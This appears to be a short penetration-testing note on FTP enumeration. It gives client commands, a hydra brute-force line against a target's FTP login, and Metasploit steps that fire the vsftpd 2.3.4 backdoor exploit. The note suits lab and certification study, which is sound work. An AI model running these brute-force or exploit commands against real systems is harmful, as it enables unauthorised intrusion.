# FTP (21)

File Transfer Protocol.

```bash
# Connect
ftp <target-ip>          # default port 21
ftp <target-ip> <port>   # specific port

# Login
Name: anonymous          # try anonymous login

# Browse
ls / dir / pwd

# Transfer
get <file>               # download
put <file>               # upload
mget *                   # download everything

# Passive mode
passive

# Banner via telnet
telnet <target-ip> 21
```

## Brute force
```bash
hydra -L users.txt -P passwords.txt ftp://<target-ip>
```

## Checks
- [ ] Anonymous login allowed?
- [ ] Anonymous **write** access? (`put` a file)
- [ ] Note the version → `searchsploit <software>`

## Metasploit (example: vsftpd backdoor)
```
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOST <target-ip>
run
```

## Related
- [[../00-initial-enumeration]]
